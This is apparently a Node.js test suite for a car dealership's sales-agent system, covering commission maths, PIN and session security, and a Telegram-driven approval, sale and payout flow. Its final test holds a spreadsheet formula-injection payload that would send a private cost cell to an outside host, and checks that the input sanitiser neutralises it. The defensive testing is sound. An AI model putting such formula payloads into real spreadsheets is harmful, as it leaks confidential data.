// Sales agents end to end, against an in-memory copy of the Sheet script (sheet/apps-script.gs) and stubbed Telegram/Gemini.
const test = require('node:test');
const assert = require('node:assert');

process.env.CRON_SECRET = process.env.CRON_SECRET || 'test-secret-0123456789abcdef0123456789';
process.env.SHEET_SCRIPT_URL = 'https://sheet.test';
process.env.OWNER_CHAT_ID = '1';
process.env.TELEGRAM_BOT_TOKEN = 't';
process.env.CLOUDINARY_CLOUD_NAME = 'cloud';
process.env.CLOUDINARY_API_KEY = 'k';
process.env.CLOUDINARY_API_SECRET = 'x';
process.env.VERCEL_DEPLOY_HOOK = '';

const A = require('../api/_agents');

test('commission split: 15% buyer, 10% finder, 25% for both, ₦100k floor only on ₦1m+ deals', () => {
  assert.deepEqual(A.commissions(4.4e6, 'TUNDE47', 'KEMI12').map((c) => [c.agent, c.role, c.amount]), [['TUNDE47', 'buyer', 660000], ['KEMI12', 'finder', 440000]]);
  assert.equal(A.commissions(4.4e6, 'TUNDE47', 'TUNDE47').reduce((t, c) => t + c.amount, 0), 1100000); // 25%
  assert.equal(A.commissions(1e6, '', 'KEMI12')[0].amount, 100000); // 10% = 100k, floor
  assert.equal(A.commissions(1.2e6, 'TUNDE47', '')[0].amount, 180000);
  assert.equal(A.commissions(800000, 'TUNDE47', '')[0].amount, 120000); // under ₦1m: plain 15%, no floor
  assert.equal(A.commissions(500000, '', 'KEMI12')[0].amount, 50000);
  assert.equal(A.commissions(-200000, 'TUNDE47', '')[0].amount, 0); // a loss pays nothing
  assert.deepEqual(A.commissions(4e6, '', ''), []);
});

test('PINs are hashed; sessions are signed, expire, and die with a PIN reset', () => {
  const h = A.hashPin('482913');
  assert.ok(!h.includes('482913'));
  assert.ok(A.checkPin('482913', h));
  assert.ok(!A.checkPin('482914', h));
  const t = A.signSession('TUNDE47', 1);
  assert.equal(A.readSession(t).c, 'TUNDE47');
  assert.equal(A.readSession(t.replace(/.$/, (c) => (c === 'A' ? 'B' : 'A'))), null); // tampered
  assert.equal(A.readSession(t, Date.now() + 31 * 864e5), null); // expired
  assert.equal(A.phone('0803 123 4567'), '2348031234567');
  assert.equal(A.phone('12'), null);
});

// ---- in-memory Sheet script ----
function fakeSheet() {
  const tabs = {
    Agents: [['CODE', 'NAME', 'PHONE', 'AREA', 'ABOUT', 'STATUS', 'PIN', 'PIN VERSION', 'FAILS', 'LOCKED UNTIL', 'APPLIED', 'APPROVED']],
    Leads: [['ID', 'AGENT', 'BUYER', 'PHONE', 'CAR', 'NOTE', 'STATUS', 'CONSENT', 'CREATED', 'UPDATED']],
    Commissions: [['ID', 'DATE', 'CAR', 'AGENT', 'ROLE', 'NET MARGIN', 'RATE', 'AMOUNT', 'STATUS', 'PAID ON']],
    Activity: [['WHEN', 'AGENT', 'ACTION', 'DETAIL']],
    Sheet1: [['ID', 'NAME', 'PRICE', 'CATEGORY', 'POWER', 'STATUS', 'IMAGE', 'DESCRIPTION', 'ENGINE START URL', 'DATE IN', 'DATE SOLD', 'BODY TYPE'], ['RATE', 'Naira Rate', '1460'],
      ['CBY-15', '2025 Toyota Camry SE', '51369.86', 'Foreign Used', 'Hybrid', 'Available', 'https://res.cloudinary.com/cloud/image/upload/q_auto/carsbyyouni/15/a', 'Blue.', '', '2026-12-11', '', 'Sedan']],
    Costs: [['ID', 'NAME', 'COST PRICE', 'SELLING PRICE', 'PROFIT', 'PROFIT (NAIRA)'], ['CBY-15', '2025 Toyota Camry SE', '46575.34', '51369.86', '3424.66', '5,000,000']],
  };
  const inbox = [{ id: 15, group: '', text: 'Camry', photos: ['F'], status: 'listed', data: null }];
  const head = (t) => tabs[t][0];
  const call = (b) => {
    switch (b.action) {
      case 'rows': return { rows: tabs[b.tab].map((r) => [...r]) };
      case 'append': {
        const t = tabs[b.tab];
        if (b.row.ID === 'auto') b.row.ID = Math.max(0, ...t.slice(1).map((r) => Number(r[0]) || 0)) + 1;
        t.push(head(b.tab).map((h) => b.row[h] ?? ''));
        return { ok: true, id: b.row.ID };
      }
      case 'update': {
        if (b.tab === 'Sheet1' && Object.keys(b.set).some((k) => !['STATUS', 'DATE SOLD'].includes(k))) return { error: 'only STATUS and DATE SOLD' };
        const t = tabs[b.tab], kc = head(b.tab).indexOf(b.key), row = t.find((r, i) => i && String(r[kc]) === String(b.id));
        if (!row) return { error: 'not found' };
        Object.entries(b.set).forEach(([k, v]) => { row[head(b.tab).indexOf(k)] = v; });
        return { ok: true };
      }
      case 'collect': { const id = inbox.length + 15; inbox.push({ id, group: b.group, text: b.text, photos: b.file_id.split(','), status: 'collecting', data: null }); return { id, created: true }; }
      case 'get': return { item: inbox.find((i) => String(i.id) === String(b.id)) || null };
      case 'agentcars': return { cars: inbox.filter((i) => i.group.startsWith(`agent:${b.code}:`)).map((i) => ({ id: i.id, day: new Date(Date.now() + 36e5).toISOString().slice(0, 10), status: i.status })) };
      case 'snapshot': return { listings: tabs.Sheet1, costs: tabs.Costs, archive: [], inbox: [] };
      default: return { error: 'unknown action ' + b.action };
    }
  };
  return { tabs, inbox, call };
}

function harness() {
  const sheet = fakeSheet(), tgSent = [];
  global.fetch = async (url, o) => {
    const b = o?.body && typeof o.body === 'string' ? JSON.parse(o.body) : {};
    if (url === process.env.SHEET_SCRIPT_URL) return { ok: true, json: async () => sheet.call(b) };
    if (String(url).includes('docs.google.com')) { // the public CSV
      const csv = sheet.tabs.Sheet1.map((r) => r.map((v) => `"${String(v).replace(/"/g, '""')}"`).join(',')).join('\n');
      return { ok: true, status: 200, text: async () => csv };
    }
    tgSent.push({ url: String(url), ...b });
    return { ok: true, json: async () => ({ ok: true, result: {} }) };
  };
  const agentApi = require('../api/agent.js');
  const tgHook = require('../api/telegram.js');
  let cookie = '';
  const call = async (a, body, method = body ? 'POST' : 'GET') => {
    let status = 200, json, headers = {};
    await agentApi({ method, query: { a }, body, headers: { cookie } }, {
      status(c) { status = c; return this; }, setHeader(k, v) { headers[k] = v; }, json(d) { json = d; }, end() {},
    });
    if (headers['Set-Cookie']) cookie = headers['Set-Cookie'].split(';')[0];
    return { status, json };
  };
  const owner = { id: 1, type: 'private' };
  const res = { status() { return this; }, json() {}, send() {}, end() {} };
  const hdr = { 'x-telegram-bot-api-secret-token': process.env.CRON_SECRET };
  const tap = (data) => tgHook({ method: 'POST', headers: hdr, body: { callback_query: { id: 'q', from: owner, data, message: { chat: owner, message_id: 3 } } } }, res);
  const text = (t) => tgHook({ method: 'POST', headers: hdr, body: { message: { chat: owner, from: owner, message_id: 4, text: t } } }, res);
  return { sheet, tgSent, call, tap, text, setCookie: (c) => { cookie = c; } };
}

test('agents: apply → you approve in Telegram → sign in → share, add buyers, send a car → /sold → /paid', async () => {
  const saved = global.fetch;
  const h = harness();
  try {
    // 1. apply (and the honeypot quietly drops bots)
    assert.equal((await h.call('apply', { name: 'Tunde Bello', phone: '0803 123 4567', area: 'Lekki', about: 'I sell Toyotas' })).status, 200);
    assert.equal((await h.call('apply', { name: 'Spam', phone: '08031234568', website: 'x' })).status, 200);
    assert.equal(h.sheet.tabs.Agents.length, 2);
    const code = h.sheet.tabs.Agents[1][0];
    assert.match(code, /^TUNDE\d{2}$/);
    assert.equal((await h.call('apply', { name: 'Tunde', phone: '08031234567' })).status, 400); // same number again
    const alert = h.tgSent.find((m) => /New agent application/.test(m.text || ''));
    assert.equal(alert.reply_markup.inline_keyboard[0][0].callback_data, 'ag:ok:' + code);

    // 2. not signed in yet
    assert.equal((await h.call('me')).status, 401);
    assert.equal((await h.call('login', { code, pin: '000000' })).status, 401); // pending: no login

    // 3. you approve: PIN comes back to you once, only its hash is stored
    h.tgSent.length = 0;
    await h.tap('ag:ok:' + code);
    const msg = h.tgSent.find((m) => /is an agent/.test(m.text || '')).text;
    const pin = msg.match(/PIN <b>(\d{6})<\/b>/)[1];
    assert.match(msg, /wa\.me\/2348031234567/);
    const row = h.sheet.tabs.Agents[1];
    assert.equal(row[5], 'active');
    assert.ok(!String(row).includes(pin));

    // 4. sign in
    assert.equal((await h.call('login', { code: code.toLowerCase(), pin: '111111' })).status, 401);
    const ok = await h.call('login', { code, pin });
    assert.equal(ok.status, 200);
    const me = await h.call('me');
    assert.equal(me.json.code, code);
    assert.equal(me.json.cars.submitted, 0);

    // 5. cars to share: no cost price, personal link
    const cars = (await h.call('cars')).json.cars;
    assert.equal(cars.length, 1);
    assert.equal(cars[0].price, '₦75,000,000');
    assert.match(cars[0].link, new RegExp(`/showroom/2025-toyota-camry-se\\?ref=${code}$`));
    assert.ok(!JSON.stringify(cars).includes('46575'));

    // 6. buyers: consent required, status moves limited, Sold is yours only
    assert.equal((await h.call('lead', { buyer: 'Ade', phone: '08099999999', car: '2025 Toyota Camry SE' })).status, 400);
    const lead = await h.call('lead', { buyer: 'Ade', phone: '08099999999', car: '2025 Toyota Camry SE', consent: true });
    assert.equal(lead.json.id, 1);
    assert.equal((await h.call('leadstatus', { id: 1, status: 'Sold' })).status, 400);
    assert.equal((await h.call('leadstatus', { id: 1, status: 'Contacted' })).status, 200);
    assert.equal((await h.call('leadstatus', { id: 1, status: 'Inspection booked' })).status, 200);
    assert.equal((await h.call('leads')).json.leads[0].status, 'Inspection booked');

    // 7. send in a car: only photos in this agent's own Cloudinary folder are accepted
    const sig = (await h.call('sign')).json;
    assert.equal(sig.folder, `carsbyyouni/agents/${code}`);
    const photo = `https://res.cloudinary.com/cloud/image/upload/v1/carsbyyouni/agents/${code}/abc.jpg`;
    assert.equal((await h.call('car', { text: '2019 Lexus RX350, 30m, Ikeja', photos: ['https://evil.example/x.jpg'] })).status, 400);
    assert.equal((await h.call('car', { text: '2019 Lexus RX350, 30m, Ikeja', photos: [`https://res.cloudinary.com/cloud/image/upload/v1/carsbyyouni/agents/OTHER11/abc.jpg`] })).status, 400);
    const sent = await h.call('car', { text: '2019 Lexus RX350, 30m, Ikeja', photos: [photo] });
    assert.equal(sent.status, 200);
    const carId = sent.json.id;
    assert.ok(h.tgSent.some((m) => m.reply_markup?.inline_keyboard?.[0]?.[0]?.callback_data === 'a:' + carId));

    // 8. /sold: car 15 sold through this agent's buyer, ₦250k extra costs → 15% of ₦4.75m
    h.tgSent.length = 0;
    await h.text(`/sold 15 ${code} 250k`);
    const com = h.sheet.tabs.Commissions[1];
    assert.deepEqual([com[3], com[4], com[7], com[8]], [code, 'buyer', 712500, 'owed']);
    assert.equal(h.sheet.tabs.Sheet1[2][5], 'Sold');
    await h.text(`/sold 15 ${code}`); // twice: refused
    assert.equal(h.sheet.tabs.Commissions.length, 2);
    assert.equal((await h.call('me')).json.commission.owed, 712500);

    // 9. you pay
    await h.text('/paid ' + code);
    assert.equal(h.sheet.tabs.Commissions[1][8], 'paid');
    assert.equal((await h.call('commissions')).json.commissions[0].status, 'paid');

    // 10. pause signs the agent out; resume and a PIN reset (old cookie dead)
    await h.text('/pause ' + code);
    assert.equal((await h.call('me')).status, 401);
    assert.equal((await h.call('login', { code, pin })).status, 403);
    await h.text('/resume ' + code);
    assert.equal((await h.call('me')).status, 200); // same session works again
    await h.text('/resetpin ' + code);
    assert.equal((await h.call('me')).status, 401);
    assert.equal((await h.call('login', { code, pin })).status, 401); // old PIN gone

    // 11. five wrong PINs lock the account for an hour
    for (let i = 0; i < 4; i++) await h.call('login', { code, pin: '999999' });
    assert.equal((await h.call('login', { code, pin: '999999' })).status, 429);
  } finally { global.fetch = saved; }
});

test('clean() stops form text becoming a Sheet formula', () => {
  assert.equal(A.clean('=IMAGE("https://x.test/?"&Costs!A1)'), 'IMAGE("https://x.test/?"&Costs!A1)');
  assert.equal(A.clean(' +cmd'), 'cmd');
  assert.equal(A.clean('@SUM(1)'), 'SUM(1)');
  assert.equal(A.clean('Tunde Bakare'), 'Tunde Bakare');
});
